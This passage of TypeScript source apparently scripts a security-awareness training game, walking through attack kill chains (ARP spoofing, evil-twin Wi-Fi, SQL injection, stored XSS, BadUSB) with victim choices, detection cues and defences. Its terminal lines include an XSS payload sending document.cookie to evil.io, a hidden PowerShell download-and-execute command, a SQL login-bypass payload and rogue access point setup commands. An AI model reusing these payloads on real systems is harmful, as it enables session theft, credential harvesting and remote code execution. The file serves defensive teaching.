      "Tools poison both ARP tables so the victim and router each believe the attacker's laptop is the other side — traffic flows through the middleman.",
    resourceArtifact: [
      "MITM Position Established",
      "ARP: 192.168.1.1 is-at aa:bb:cc:11:22:33 (attacker)\nARP: 192.168.1.42 is-at aa:bb:cc:11:22:33 (attacker)\nip_forward=1 — victim stays online, unaware",
    ],
    resourceDetection:
      "DAI drops forged ARP frames at the switch port; certificate warnings catch HTTPS interception attempts.",
    choiceAt: 2,
    choices: [
      {
        id: "cleartext",
        label: "Stay on legacy HTTP/intranet over this open LAN",
        safe: false,
        feedback:
          "On a poisoned LAN, cleartext HTTP hands passwords and cookies to anyone sniffing. HTTPS/HSTS everywhere (or a VPN) is what makes the middleman blind.",
      },
      {
        id: "vpn-https",
        label: "Switch to HTTPS-only + always-on VPN",
        safe: true,
        feedback:
          "Right — even if packets detour through the attacker, TLS 1.3/VPN payloads are encrypted end-to-end. The sniffer gets ciphertext and timing metadata only.",
      },
    ],
    post: [
      {
        title: "4. Session Tokens Harvested From the Stream",
        packetLabel: "TOKEN HARVEST",
        protocol: "HTTPS",
        color: "red",
        narration:
          "Any downgraded or cleartext session leaks its cookie into the capture. Replaying it skips the login entirely.",
        artifactTitle: "Sniffed Session Material",
        artifactBody:
          "CAPTURE: 142 packets/min from 192.168.1.42\nFOUND: session cookie + basic-auth header (legacy app)\nREPLAY: → full intranet session as victim",
        howToPrevent: "HSTS preload, TLS 1.3 everywhere, HttpOnly cookies, VPN on untrusted networks.",
        mitreId: "T1557.002",
        pattern: "arp",
        terminalLines: [
          "$ tcpdump -i eth0 -A 'http' | grep -i cookie",
          "[hit] Cookie: session=… (legacy intranet)",
          "[ok] replaying as 192.168.1.42 user",
        ],
        detectionOpportunity:
          "Duplicate-MAC/IP bindings flipping gateway MACs, plus TLS-downgrade alerts, are the network-side tells.",
      },
    ],
  },
  "kc-evil-twin": {
    reconLines: [
      "$ airodump-ng wlan0mon  # survey SSIDs at the cafe",
      "[ap] Cafe_Free_WiFi  BSSID 84:…:f1  ch6  -58dBm (real)",
      "$ # clone it stronger: same name, open, -32dBm from attacker laptop",
    ],
    reconNarration:
      "The attacker finds the café's real Wi-Fi name, then broadcasts a stronger fake with the exact same name right beside it.",
    reconArtifact: [
      "802.11 Reconnaissance",
      "REAL AP: Cafe_Free_WiFi (ch6, -58 dBm)\nROGUE AP: Cafe_Free_WiFi (ch6, -32 dBm, stronger)\nSECURITY: both OPEN — names prove nothing",
    ],
    reconDetection:
      "Enterprise WLANs use WPA3-Enterprise with cert validation; open SSIDs can never prove identity.",
    resourceLines: [
      "$ hostapd cafe.conf  # SSID=Cafe_Free_WiFi, open",
      "$ dnsmasq --dhcp-range=10.0.0.10,50  # rogue DNS/DHCP",
      "[ok] all DNS answers -> 10.0.0.1 captive portal",
    ],
    resourceNarration:
      "A rogue access point plus a fake DNS server are stood up, so every website a victim opens lands on the attacker's login page.",
    resourceArtifact: [
      "Rogue AP + Captive Portal Kit",
      "SSID: Cafe_Free_WiFi | BSSID de:ad:be:ef:00:01\nDHCP: 10.0.0.10-50  •  DNS: *.google.com -> 10.0.0.1\nPORTAL: 'Sign in with Microsoft to unlock Wi-Fi'",
    ],
    resourceDetection:
      "Disabling auto-join + VPN-before-browsing defeats rogue-AP harvesting even on a cloned SSID.",
    choiceAt: 2,
    choices: [
      {
        id: "portal-login",
        label: "Enter work/Microsoft password in the Wi-Fi popup",
        safe: false,
        feedback:
          "That popup is the attacker's page on 10.0.0.1 — corporate passwords typed into captive portals go straight to the rogue AP.",
      },
      {
        id: "hotspot",
        label: "Use phone hotspot / VPN, never enter SSO in a Wi-Fi popup",
        safe: true,
        feedback:
          "Correct. Real captive portals never need your corporate email password. A hotspot or always-on VPN removes the middleman entirely.",
      },
    ],
    post: [
      {
        title: "4. Credentials Tested Against Real SSO Immediately",
        packetLabel: "CRED TESTING",
        protocol: "HTTPS",
        color: "red",
        narration:
          "Captured passwords are tried against the real Microsoft/Google sign-in within minutes, while they're still fresh.",
        artifactTitle: "Post-Capture Credential Testing",
        artifactBody:
          "POST login.microsoftonline.com (captured creds)\nRESULT: valid -> MFA push triggered at 02:14\nNEXT: password spraying across other services",
        howToPrevent: "Passkeys + unique passwords; report fake portals so venues warn customers.",
        mitreId: "T1110",
        pattern: "http",
        terminalLines: [
          "[captured] victim@corp.com / ••••••••",
          "$ test_creds login.microsoftonline.com … [VALID]",
          "[ok] MFA push sent — racing the real owner",
        ],
        detectionOpportunity:
          "SSO alerts for sign-ins minutes after a café Wi-Fi portal login (odd hour/IP) are a strong joint signal.",
      },
    ],
  },
  "kc-sqli": {
    reconLines: [
      "$ # probe login + search params with a single quote",
      "GET /search?q=test'  ->  SQL syntax error (verbose!)",
      "[found] backend concatenates input: ' … ' AND pass='…'",
    ],
    reconNarration:
      "The attacker types a single quote into ordinary fields. A database error leaking back proves the app pastes raw input into SQL.",
    reconArtifact: [
      "Injection Reconnaissance",
      "PROBE: q=test' -> SQL syntax error page\nCAUSE: string-concatenated queries\nLEAK: table/column names in error text",
    ],
    reconDetection:
      "Generic error pages + WAF rules on quote/SQL-keyword probes hide the fingerprint.",
    resourceLines: [
      "$ sqlmap -u 'https://app.example/login' --data=\"u=a*&p=x\"",
      "[plan] tautology payload: admin' OR '1'='1' -- ",
      "$ # goal: comment out password check, first row wins",
    ],
    resourceNarration:
      "A classic tautology payload is prepared: it rewrites the query so the password condition is commented away entirely.",
    resourceArtifact: [
      "Payload Preparation",
      "PAYLOAD: admin' OR '1'='1' --\nEFFECT: SELECT … WHERE user='admin' OR '1'='1' --' AND pass=…\nPASSWORD CHECK: commented out",
    ],
    resourceDetection:
      "Parameterized queries make the payload a literal username string — nothing executes.",
    choiceAt: 1,
    choices: [
      {
        id: "concatenate",
        label: "Keep string-concatenated queries (dev shortcut)",
        safe: false,
        feedback:
          "Concatenation is the vulnerability: user input becomes SQL syntax. One quote in any field rewrites the query's logic.",
      },
      {
        id: "parameterize",
        label: "Use prepared statements / ORM bindings",
        safe: true,
        feedback:
          "Correct fix. Bound parameters force the payload to be treated as data — ' OR '1'='1' matches zero rows and the login simply fails.",
      },
    ],
    post: [
      {
        title: "4. Admin Session Used to Dump the Users Table",
        packetLabel: "DATA DUMP",
        protocol: "C2",
        color: "red",
        narration:
          "Bypassing login is only step one. With an admin session the attacker exports every user row — emails, hashes, roles.",
        artifactTitle: "Exfiltration via Admin Session",
        artifactBody:
          "GET /admin/users/export -> 200 OK\nROWS: 12,408 (emails, password hashes, roles)\nNEXT: offline cracking + credential stuffing",
        howToPrevent: "Least-privilege DB accounts, prepared statements, and export alerting.",
        mitreId: "T1190",
        pattern: "exfil",
        terminalLines: [
          "[session] admin cookie issued (no password)",
          "$ GET /admin/users/export",
          "[ok] 12,408 rows dumped — hashes to crack offline",
        ],
        detectionOpportunity:
          "Bulk exports by a brand-new admin session that never typed a password correctly is a five-alarm signal.",
      },
    ],
  },
  "kc-stored-xss": {
    reconLines: [
      "$ # create account, post comment with <img onerror> probe",
      "[test] payload renders as LIVE script -> stored XSS confirmed",
      "$ # check: session cookie HttpOnly? CSP present?",
    ],
    reconNarration:
      "The attacker posts a harmless-looking probe. If it executes as script in other users' browsers, the comment field is a stored-XSS hole.",
    reconArtifact: [
      "Stored-XSS Reconnaissance",
      "PROBE: <img src=x onerror=…> in comment\nRESULT: executes in viewers' browsers\nCOOKIE FLAGS: HttpOnly missing • CSP: none",
    ],
    reconDetection:
      "Output-encoding regression tests + a strict CSP turn the probe into inert text.",
    resourceLines: [
      "$ # weaponize: steal document.cookie -> evil.io collector",
      "<img src=x onerror=\"fetch('https://evil.io/?c='+document.cookie)\">",
      "[ok] payload stored in DB — fires for every viewer incl. admins",
    ],
    resourceNarration:
      "The real payload is tuned to read the session cookie and beacon it out the moment any victim — ideally an admin — opens the page.",
    resourceArtifact: [
      "Weaponized Stored Payload",
      "STORED: <img onerror=fetch(evil.io?c=+document.cookie)>\nTRIGGER: any user/admin viewing the ticket\nTARGET: session_id cookie (JS-readable today)",
    ],
    resourceDetection:
      "HttpOnly cookies + CSP `script-src 'self'` neutralize execution and cookie access.",
    choiceAt: 1,
    choices: [
      {
        id: "raw-html",
        label: "Render comments as raw HTML (rich text shortcut)",
        safe: false,
        feedback:
          "Raw rendering is the bug: stored attacker script runs in every viewer's browser with their session attached.",
      },
      {
        id: "escape-csp",
        label: "Auto-escape output + strict CSP + HttpOnly cookies",
        safe: true,
        feedback:
          "Correct defense-in-depth: escaping makes the payload inert text, CSP blocks inline beacons, and HttpOnly hides the cookie from JavaScript anyway.",
      },
    ],
    post: [
      {
        title: "5. Admin Session Hijacked, Actions Forged",
        packetLabel: "SESSION HIJACK",
        protocol: "C2",
        color: "red",
        narration:
          "With the admin cookie the attacker performs actions as the admin — resetting accounts and planting a backdoor admin.",
        artifactTitle: "Forged Admin Actions",
        artifactBody:
          "USING: session_id=adm_88291ab… (stolen)\nACTIONS: password reset x3, new admin 'support-temp' created",
        howToPrevent: "HttpOnly/SameSite cookies, CSP, and step-up auth for sensitive admin actions.",
        mitreId: "T1539",
        pattern: "exfil",
        terminalLines: [
          "[cookie] session_id=adm_88291ab… captured",
          "$ POST /admin/users/reset … as admin",
          "[ok] backdoor admin created: support-temp",
        ],
        detectionOpportunity:
          "Admin actions from a session whose cookie was just beaconed to a new domain — plus CSP violation reports — catch this fast.",
      },
    ],
  },
  "kc-usb-drop": {
    reconLines: [
      "$ # fake label: nothing sells curiosity like '2026 Salaries'",
      "[plant] 15 drives: lobbies, parking, conference rooms",
      "$ # BadUSB: enumerates as keyboard, types in 2 seconds",
    ],
    reconNarration:
      "The attacker doesn't hack the network first — they hack human curiosity, leaving convincingly labeled drives where employees will find them.",
    reconArtifact: [
      "Physical Baiting Recon",
      "LABEL: 'Q4_Confidential_Salaries.xlsx' / '2026 Salaries'\nPLACEMENT: lobby, parking lot, meeting rooms\nDEVICE: BadUSB HID (keyboard impersonator)",
    ],
    reconDetection:
      "Clear 'turn found drives into Security' policy + USB device allowlisting defeats the lure socially and technically.",
    resourceLines: [
      "$ ducky-script: WIN+R -> powershell -w hidden IEX <c2.ps1>",
      "[ok] payload typed at 1200 wpm — faster than any human",
      "$ # no files, no clicks: keystrokes ARE the exploit",
    ],
    resourceNarration:
      "Inside, the drive isn't storage at all — it's a fake keyboard pre-programmed to type a hidden PowerShell download command.",
    resourceArtifact: [
      "BadUSB Payload",
      "HID INJECT: Win+R, powershell -w hidden,\nIEX (New-Object Net.WebClient).DownloadString(c2)\nSPEED: full command in ~2 seconds",
    ],
    resourceDetection:
      "MDM/EDR USB allowlists reject unknown HID vendor IDs before keystrokes land.",
    choiceAt: 0,
    choices: [
      {
        id: "plug",
        label: "Plug it in to see whose drive it is",
        safe: false,
        feedback:
          "Good intentions, instant compromise: the 'drive' typed a reverse-shell command before the file manager even opened. Found media goes straight to Security — never into a machine.",
      },
      {
        id: "turn-in",
        label: "Don't plug it in — hand it to Security/IT",
        safe: true,
        feedback:
          "Exactly right. Security can inspect it in an isolated lab, warn the building, and the HID injection never fires.",
      },
    ],
    post: [
      {
        title: "4. Reverse Shell Beacons Out Through the Firewall",
        packetLabel: "REVERSE SHELL",
        protocol: "C2",
        color: "red",
        narration:
          "Outbound connections are usually allowed, so the reverse shell sails through the perimeter and hands the attacker a terminal inside the LAN.",
        artifactTitle: "C2 Reverse Shell (T1071)",
        artifactBody:
          "CONNECT: corp-laptop-04 -> 91.214.124.19:443\nPRIVILEGE: logged-in user (lateral movement begins)",
        howToPrevent: "Egress filtering/alerting, USB control, and constrained PowerShell.",
        mitreId: "T1071",
        pattern: "beacon",
        terminalLines: [
          "[shell] corp-laptop-04:443 <- 91.214.124.19",
          "$ whoami  ->  acme\\j.patel",
          "[ok] remote terminal inside the LAN",
        ],
        detectionOpportunity:
          "Workstation-to-hosting-IP beacons seconds after a new USB device mounts is a textbook high-fidelity alert.",
      },
    ],
  },
};

/**
 * Second decision gate per chain (Phase B). The primary gate in each
 * ChainScript fires first; a SAFE primary choice blocks the chain, so these
 * second gates are only reachable after a risky first choice — branching
 * consequences with the existing blocked-at-step engine. `at` is an index
 * into the ORIGINAL chain.steps.
 */
const EXTRA_GATES: Record<string, { at: number; choices: VictimChoice[] }[]> = {
  "kc-kids-coins": [
    {
      at: 2,
      choices: [
        {
          id: "type-password",
          label: "Type the password into the fake sign-in page",
          safe: false,
          feedback:
            "The password was typed into the scammer's page, not the game. They change it immediately, trade the items away, and message your friends for theirs.",
        },
        {
          id: "close-tell",
          label: "Close the page and tell a trusted adult right now",
          safe: true,
          feedback:
            "Correct — nothing was typed anywhere. A parent or teacher can report the bot so it can't trick other players.",
        },
      ],
    },
  ],
  "kc-basic-giveaway": [
    {
      at: 1,
      choices: [
        {
          id: "tap-link",
          label: "Tap the short link from the giveaway post",
          safe: false,
          feedback:
            "The 302 redirect lands on nitro-steal-login.xyz with a fake Discord login. The short link hid the destination until after the tap.",
        },
        {
          id: "expand-first",
          label: "Preview/expand the link before tapping anything",
          safe: true,
          feedback:
            "Right — expanding exposed the real domain before any click, and the fake page never loads.",
        },
      ],
    },
  ],
  "kc-smtp-phish": [
    {
      at: 3,
      choices: [
        {
          id: "submit-creds",
          label: "Submit the password on the cloned portal",
          safe: false,
          feedback:
            "Credentials were POSTed to the attacker's collector and relayed/saved for mailbox access within seconds.",
        },
        {
          id: "real-portal",
          label: "Stop — report it and use only the real portal bookmark",
          safe: true,
          feedback:
            "Correct last-second save. The real Microsoft portal is reached from your own bookmark, never from an email button.",
        },
      ],
    },
  ],
  "kc-macro-ransomware": [
    {
      at: 2,
      choices: [
        {
          id: "click-through",
          label: "Click through the security warning to open it anyway",
          safe: false,
          feedback:
            "Overriding the warning let the stage-2 payload run in memory. On real endpoints this is where EDR isolation is the last fast off-ramp.",
        },
        {
          id: "isolate-call",
          label: "Stop, isolate this PC, and call IT/SOC immediately",
          safe: true,
          feedback:
            "Exactly right — isolating the host before the dropper beacons out turns a potential outbreak into a single contained incident.",
        },
      ],
    },
  ],
  "kc-mfa-fatigue": [
    {
      at: 1,
      choices: [
        {
          id: "follow-fake-it",
          label: "Follow the fake-IT Slack DM and approve the push",
          safe: false,
          feedback:
            "The 'IT' message came from an external account with a lookalike name. Real IT never asks you to approve a push you didn't request.",
        },
        {
          id: "verify-it",
          label: "Verify with IT via the official channel first",
          safe: true,
          feedback:
            "Correct — calling IT on the known internal number exposes the impersonator before any approval happens.",
        },
      ],
    },
  ],
  "kc-aitm-proxy": [
    {
      at: 0,
      choices: [
        {
          id: "open-lure",
          label: "Open the sign-in link from the message",
          safe: false,
          feedback:
            "You landed on a pixel-perfect login — proxied live from the real IdP. The padlock was valid; the registrable domain (edge-auth.net) was the tell.",
        },
        {
          id: "type-known",
          label: "Type the known SSO address yourself instead",
          safe: true,
          feedback:
            "Right — hand-typing the known address bypasses the lure entirely and reaches the genuine IdP.",
        },
      ],
    },
  ],
  "kc-oauth-consent": [
    {
      at: 0,
      choices: [
        {
          id: "open-link",
          label: "Click the sign-in link in the email",
          safe: false,
          feedback:
            "The link points at the genuine Microsoft authorize endpoint, so it looks safe — the attack is in the app + scopes behind it, not the domain.",
        },
        {
          id: "known-bookmark",
          label: "Ignore the link; open Microsoft 365 from your bookmark",
          safe: true,
          feedback:
            "Correct — you reach the real apps without ever touching the rogue app's consent flow.",
        },
      ],
    },
  ],
  "kc-arp-mitm": [
    {
      at: 1,
      choices: [
        {
          id: "ignore-warn",
          label: "Ignore the certificate warning and continue",
          safe: false,
          feedback:
            "Clicking through certificate warnings on a shared LAN is how the middleman stays invisible while traffic detours through their NIC.",
        },
        {
          id: "disconnect",
          label: "Disconnect from this LAN; switch to trusted network/VPN",
          safe: true,
          feedback:
            "Correct — leaving the poisoned segment (or tunnelling with a VPN) starves the sniffing position immediately.",
        },
      ],
    },
  ],
  "kc-evil-twin": [
    {
      at: 1,
      choices: [
        {
          id: "auto-connect",
          label: "Auto-connect to the stronger open SSID",
          safe: false,
          feedback:
            "Your device silently affiliated to the rogue AP. Every DNS answer now points at the attacker's captive portal.",
        },
        {
          id: "stay-hotspot",
          label: "Stay on your cellular hotspot instead",
          safe: true,
          feedback:
            "Right — a personal hotspot has a cryptographically authenticated network; the cloned café SSID never gets a chance.",
        },
      ],
    },
  ],
  "kc-sqli": [
    {
      at: 2,
      choices: [
        {
          id: "keep-live",
          label: "Keep the vulnerable login live for real users",
          safe: false,
          feedback:
            "Every minute the concatenated query stays live, anyone can mint an admin session with ' OR '1'='1' -- and dump the users table.",
        },
        {
          id: "patch-reset",
          label: "Take login offline, patch to prepared statements, reset sessions",
          safe: true,
          feedback:
            "Correct incident response: patch the query binding, revoke all sessions minted by the bypass, and rotate credentials.",
        },
      ],
    },
  ],
  "kc-stored-xss": [
    {
      at: 2,
      choices: [
        {
          id: "open-ticket",
          label: "Open the ticket as admin without checking the comment",
          safe: false,
          feedback:
            "Viewing the page executed the stored script in the admin browser and read document.cookie — the session was never HttpOnly.",
        },
        {
          id: "quarantine",
          label: "Quarantine the comment, escape output, force re-login",
          safe: true,
          feedback:
            "Right — escaping renders the payload inert, and forcing re-auth invalidates any cookie that may have leaked.",
        },
      ],
    },
  ],
  "kc-usb-drop": [
    {
      at: 2,
      choices: [
        {
          id: "keep-working",
          label: "Ignore the unknown-device alert and keep working",
          safe: false,
          feedback:
            "The reverse shell is already beaconing out; ignoring the device alert gives it dwell time to move laterally across the LAN.",
        },
        {
          id: "isolate-laptop",
          label: "Isolate the laptop from the network and call Security",
          safe: true,
          feedback:
            "Correct — network isolation at first beacon is the fastest way to contain a BadUSB compromise before lateral movement.",
        },
      ],
    },
  ],
};

function nodeByKind(chain: KillChain, kinds: FlowNode["kind"][]): FlowNode {
  return (
    chain.nodes.find((n) => kinds.includes(n.kind)) ??
    chain.nodes[Math.min(1, chain.nodes.length - 1)] ??
    chain.nodes[0]
  );
}

function sceneFor(chainId: string, origIdx: number): SceneKind {
  switch (chainId) {
    case "kc-kids-coins":
      return "game-chat";
    case "kc-basic-giveaway":
      return origIdx >= 2 ? "browser-idp" : "game-chat";
    case "kc-smtp-phish":
      return origIdx === 0 ? "attacker-desk" : origIdx === 1 ? "network" : origIdx === 2 ? "email" : "browser-idp";
    case "kc-macro-ransomware":
      return origIdx <= 1 ? "word-macro" : "usb-desktop";
    case "kc-mfa-fatigue":
      return origIdx === 1 ? "phone-mfa" : "browser-idp";
    case "kc-aitm-proxy":
      return "browser-idp";
    case "kc-oauth-consent":
      return origIdx >= 1 ? "oauth-consent" : "email";
    case "kc-arp-mitm":
      return "network";
    case "kc-evil-twin":
      return origIdx >= 2 ? "wifi-portal" : "network";
    case "kc-sqli":
      return "webapp";
    case "kc-stored-xss":
      return "browser-xss";
    case "kc-usb-drop":
      return "usb-desktop";
    default:
      return "network";
  }
}

/** Age-appropriate post-chain scene for the enrichment phases. */
function postSceneFor(chainId: string): SceneKind {
  switch (chainId) {
    case "kc-aitm-proxy":
    case "kc-oauth-consent":
    case "kc-smtp-phish":
      return "browser-idp";
    case "kc-macro-ransomware":
      return "usb-desktop";
    case "kc-mfa-fatigue":
      return "phone-mfa";
    case "kc-evil-twin":
      return "wifi-portal";
    case "kc-usb-drop":
      return "usb-desktop";
    case "kc-kids-coins":
    case "kc-basic-giveaway":
      return "game-chat";
    default:
      return "webapp";
  }
}

const ORIG_TACTICS = [
  "Initial Access",
  "Execution",
  "Credential Access",
  "Command & Control",
  "Impact",
];

const PROTOCOL_PATTERN: Record<PacketStep["protocol"], PacketPattern> = {
  SMTP: "smtp",
  DNS: "dns",
  HTTPS: "http",
  OAUTH: "oauth",
  "SMB/DOC": "exec",
  "SMS/DM": "dm",
  C2: "beacon",
};

function genericTerminalLines(chain: KillChain, step: PacketStep): string[] {
  const bodyLines = step.artifactBody
    .split("\n")
    .map((l) => l.trim())
    .filter(Boolean)
    .slice(0, 2);
  const cmds: string[] = [
    `$ # phase artifact: ${step.artifactTitle}`,
    ...bodyLines.map((l) => (l.startsWith("http") || l.includes("POST") || l.includes("GET") ? `> ${l.slice(0, 88)}` : `[log] ${l.slice(0, 88)}`)),
  ];
  if (step.protocol === "DNS") cmds.unshift("$ dig +short TXT _dmarc.company.com  # SPF/DKIM/DMARC check");
  if (step.protocol === "SMTP") cmds.unshift("$ tcpdump -i eth0 port 25 -nn  # watch the forged envelope land");
  if (step.protocol === "OAUTH") cmds.unshift("$ curl -s https://login.microsoftonline.com/common/oauth2/v2.0/token …");
  if (step.protocol === "SMB/DOC") cmds.unshift("PS C:\\Users\\victim> winword.exe -> cmd.exe -> powershell.exe -enc …");
  if (step.protocol === "C2") cmds.unshift("[beacon] jitter=18% interval=60s — check-in queued");
  void chain;
  return cmds.slice(0, 4);
}

export interface BuiltPhases {
  steps: PacketStep[];
  meta: PhaseMeta[];
}

export function buildPhases(chain: KillChain): BuiltPhases {
  const script = SCRIPTS[chain.id];
  const steps: PacketStep[] = [];
  const meta: PhaseMeta[] = [];

  const attackerNode = chain.nodes[0];
  const victimNode = nodeByKind(chain, ["victim"]);
  const infraNode = nodeByKind(chain, ["relay", "proxy", "idp", "cloud", "dns"]);
  const c2Node = nodeByKind(chain, ["c2"]) ?? victimNode;

  const pushPhase = (step: PacketStep, m: PhaseMeta) => {
    steps.push(step);
    const chainTools = CHAIN_TOOLS[chain.id] ?? [];
    const seen = new Set<string>();
    const tools = [...chainTools, ...(TOOLS_BY_PATTERN[m.packetPattern] ?? [])].filter((t) => {
      const k = `${t.side}:${t.name}`;
      if (seen.has(k)) return false;
      seen.add(k);
      return true;
    });
    meta.push({
      ...m,
      simpleNarration:
        m.simpleNarration ??
        (m.isPrePhase
          ? m.tactic === "Reconnaissance"
            ? "Before attacking, the stranger quietly learns who you are and what you trust — all from public information."
            : "The attacker builds the trap: fake accounts, lookalike websites and ready-made messages."
          : SIMPLE_BY_PATTERN[m.packetPattern] ?? step.narration),
      tools: m.tools ?? tools,
    });
  };

  if (script) {
    // 1) Reconnaissance
    pushPhase(
      {
        id: `${chain.id}-recon`,
        from: attackerNode.id,
        to: infraNode.id === attackerNode.id ? victimNode.id : infraNode.id,
        packetLabel: "OSINT SWEEP",
        protocol: "DNS",
        color: "amber",
        title: "Phase 0. Reconnaissance — Attacker Studies the Target",
        narration: script.reconNarration,
        artifactTitle: script.reconArtifact[0],
        artifactBody: script.reconArtifact[1],
        howToPrevent: "Reduce public exposure of staff, processes and naming patterns attackers imitate.",
      },
      {
        id: `${chain.id}-recon`,
        tactic: "Reconnaissance",
        scene: "attacker-desk",
        terminalLines: script.reconLines,
        dwellLabel: "Day −7 → Day −1 • attacker off-network",
        detectionOpportunity: script.reconDetection,
        packetPattern: "dns",
        durationMs: 2400,
        isPrePhase: true,
      }
    );

    // 2) Resource Development
    pushPhase(
      {
        id: `${chain.id}-resource`,
        from: attackerNode.id,
        to: infraNode.id,
        packetLabel: "INFRA SETUP",
        protocol: "HTTPS",
        color: "violet",
        title: "Phase 0b. Resource Development — Weapon & Infrastructure Ready",
        narration: script.resourceNarration,
        artifactTitle: script.resourceArtifact[0],
        artifactBody: script.resourceArtifact[1],
        howToPrevent: "Monitor newly registered lookalike domains and certificate-transparency logs for your brand.",
      },
      {
        id: `${chain.id}-resource`,
        tactic: "Resource Development",
        scene: "attacker-desk",
        terminalLines: script.resourceLines,
        dwellLabel: "Day −1 • hours before delivery",
        detectionOpportunity: script.resourceDetection,
        packetPattern: "tls",
        durationMs: 2400,
        isPrePhase: true,
      }
    );
  }

  // 3) Original steps, enriched (+ victim choice gates: primary + Phase B extra)
  const gatesByOrigIdx = new Map<number, VictimChoice[]>();
  if (script) gatesByOrigIdx.set(script.choiceAt, script.choices);
  for (const g of EXTRA_GATES[chain.id] ?? []) gatesByOrigIdx.set(g.at, g.choices);

  chain.steps.forEach((step, i) => {
    const pattern =
      chain.id === "kc-mfa-fatigue" && i === 1
        ? "push"
        : chain.id === "kc-arp-mitm"
          ? "arp"
          : chain.id === "kc-basic-giveaway" && i === 1
            ? "redirect"
            : PROTOCOL_PATTERN[step.protocol];
    const gateChoices = gatesByOrigIdx.get(i);
    pushPhase(step, {
      id: `${chain.id}-s${i}`,
      tactic: ORIG_TACTICS[Math.min(i, ORIG_TACTICS.length - 1)],
      scene: sceneFor(chain.id, i),
      terminalLines: genericTerminalLines(chain, step),
      dwellLabel: step.protocol === "C2" ? "Minutes • beaconing" : "Seconds → minutes • victim-side",
      detectionOpportunity: step.howToPrevent,
      packetPattern: pattern,
      durationMs: 2800,
      victimChoices: gateChoices,
    });
  });

  // 4) Persistence / C2 / Impact post-phases
  if (script) {
    script.post.forEach((p, j) => {
      pushPhase(
        {
          id: `${chain.id}-post${j}`,
          from: j === 0 ? victimNode.id : infraNode.id,
          to: c2Node.id === victimNode.id ? infraNode.id : c2Node.id,
          packetLabel: p.packetLabel,
          protocol: p.protocol,
          color: p.color,
          title: p.title,
          narration: p.narration,
          artifactTitle: p.artifactTitle,
          artifactBody: p.artifactBody,
          howToPrevent: p.howToPrevent,
          mitreId: p.mitreId,
        },
        {
          id: `${chain.id}-post${j}`,
          tactic:
            p.pattern === "exfil"
              ? "Impact"
              : p.pattern === "beacon"
                ? "Command & Control"
                : "Persistence / Follow-on",
          scene: postSceneFor(chain.id),
          terminalLines: p.terminalLines,
          dwellLabel: "Hours → weeks • dwell time",
          detectionOpportunity: p.detectionOpportunity,
          packetPattern: p.pattern,
          durationMs: 2800,
          isPostPhase: true,
        }
      );
    });
  }

  return { steps, meta };
}
